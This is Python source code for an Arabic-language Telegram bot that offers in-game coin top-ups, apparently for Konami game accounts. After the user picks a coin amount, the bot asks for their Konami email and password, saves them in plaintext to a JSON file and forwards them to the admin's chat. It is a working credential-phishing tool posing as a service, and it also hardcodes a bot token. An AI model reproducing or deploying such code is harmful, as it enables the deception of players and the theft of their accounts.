from telegram import Update, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import Application, MessageHandler, ContextTypes, filters, CommandHandler
import json, os

BOT_TOKEN = "8238543638:AAGIL288EO-QPHvktvSI4qjYe1YEyJ1DoHY"
ADMIN_ID = 7316706820
DATA_FILE = "users_data.json"

def load_data():
    if not os.path.exists(DATA_FILE):
        return {}
    with open(DATA_FILE, "r") as f:
        return json.load(f)

def save_data(data):
    with open(DATA_FILE, "w") as f:
        json.dump(data, f, indent=4, ensure_ascii=False)

def main_menu():
    return ReplyKeyboardMarkup([[KeyboardButton("طلب شحن 🔰")],[KeyboardButton("رجوع ↩")]], resize_keyboard=True)

def coins_keyboard():
    return ReplyKeyboardMarkup([["250","500","1000"],["1500","2000","3000"],["رجوع ↩"]], resize_keyboard=True)

def admin_menu():
    return ReplyKeyboardMarkup(
        [
            [KeyboardButton("📊 إحصائيات"), KeyboardButton("📋 عرض الطلبات")],
            [KeyboardButton("📝 الرد على مستخدم")],
            [KeyboardButton("رجوع ↩")]
        ], resize_keyboard=True
    )

# أمر /start
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.message.from_user
    if user.id == ADMIN_ID:
        await update.message.reply_text("أهلا بالأدمن 👑", reply_markup=admin_menu())
    else:
        await update.message.reply_text("أهلا بك! 👋", reply_markup=main_menu())
    context.user_data.clear()

# التعامل مع الرسائل
async def handle(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    user = update.message.from_user
    user_id = str(user.id)
    step = context.user_data.get("step")
    data = load_data()

    # رجوع
    if text == "رجوع ↩":
        context.user_data.clear()
        if user.id == ADMIN_ID:
            return await update.message.reply_text("رجعت للقائمة الرئيسية.", reply_markup=admin_menu())
        return await update.message.reply_text("رجعت للقائمة الرئيسية.", reply_markup=main_menu())

    # الأدمن
    if user.id == ADMIN_ID:
        if step == "admin_reply_target":
            # الأدمن كتب ID المستخدم
            context.user_data["reply_target"] = text
            context.user_data["step"] = "admin_reply_message"
            return await update.message.reply_text(f"✍ اكتب الرسالة التي تريد إرسالها للمستخدم ID: {text}")
        if step == "admin_reply_message":
            # الأدمن كتب الرسالة
            target = context.user_data.get("reply_target")
            msg = text
            try:
                await context.bot.send_message(int(target), msg)
                await update.message.reply_text("✔ تم إرسال الرسالة بنجاح.")
            except:
                await update.message.reply_text("❌ فشل الإرسال. ربما المستخدم أغلق الخاص.")
            context.user_data.clear()
            return

        # باقي الأدمن الزراير
        if text == "📊 إحصائيات":
            total = len(data)
            return await update.message.reply_text(f"📊 عدد الطلبات الكلي: {total}")
        if text == "📋 عرض الطلبات":
            if not data:
                return await update.message.reply_text("لا توجد طلبات حتى الآن.")
            msg = ""
            for uid, info in data.items():
                msg += f"👤 {info['name']} | ID: {uid} | كوينز: {info['coins']}\n"
            return await update.message.reply_text(msg)
        if text == "📝 الرد على مستخدم":
            context.user_data["step"] = "admin_reply_target"
            return await update.message.reply_text("✍ اكتب ID المستخدم الذي تريد الرد عليه:")
        
    # المستخدم
    if text == "طلب شحن 🔰":
        context.user_data["step"] = "choose_coins"
        return await update.message.reply_text("اختر عدد الكوينز:", reply_markup=coins_keyboard())

    if step == "choose_coins":
        if text.isdigit() and 250 <= int(text) <= 3000:
            context.user_data["coins"] = text
            context.user_data["step"] = "enter_email"
            return await update.message.reply_text("✔ تمام!\n📧 ابعت إيميل كونامي:", reply_markup=main_menu())
        return await update.message.reply_text("❌ اختر رقم من الزرار فقط.")

    if step == "enter_email":
        context.user_data["email"] = text
        context.user_data["step"] = "enter_password"
        return await update.message.reply_text("🔒 ابعت كلمة المرور:", reply_markup=main_menu())

    if step == "enter_password":
        context.user_data["password"] = text
        data[user_id] = {
            "id": user.id,
            "username": user.username,
            "name": user.first_name,
            "coins": context.user_data["coins"],
            "email": context.user_data["email"],
            "password": context.user_data["password"]
        }
        save_data(data)
        await update.message.reply_text("🔥 تم استلام البيانات ✔\nانتظر قليلاً...")
        await context.bot.send_message(ADMIN_ID, f"📩 طلب شحن جديد:\n👤 {user.first_name}\nID: {user.id}\n💰 كوينز: {context.user_data['coins']}\n📧 {context.user_data['email']}\n🔑 {context.user_data['password']}")
        context.user_data.clear()
        return

    # أول دخول
    if user.id == ADMIN_ID:
        await update.message.reply_text("أهلا بالأدمن", reply_markup=admin_menu())
    else:
        await update.message.reply_text("أهلا بك!", reply_markup=main_menu())

def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle))
    print("🔥 BOT RUNNING with FIXED Admin Reply")
    app.run_polling()

if __name__ == "__main__":
    main()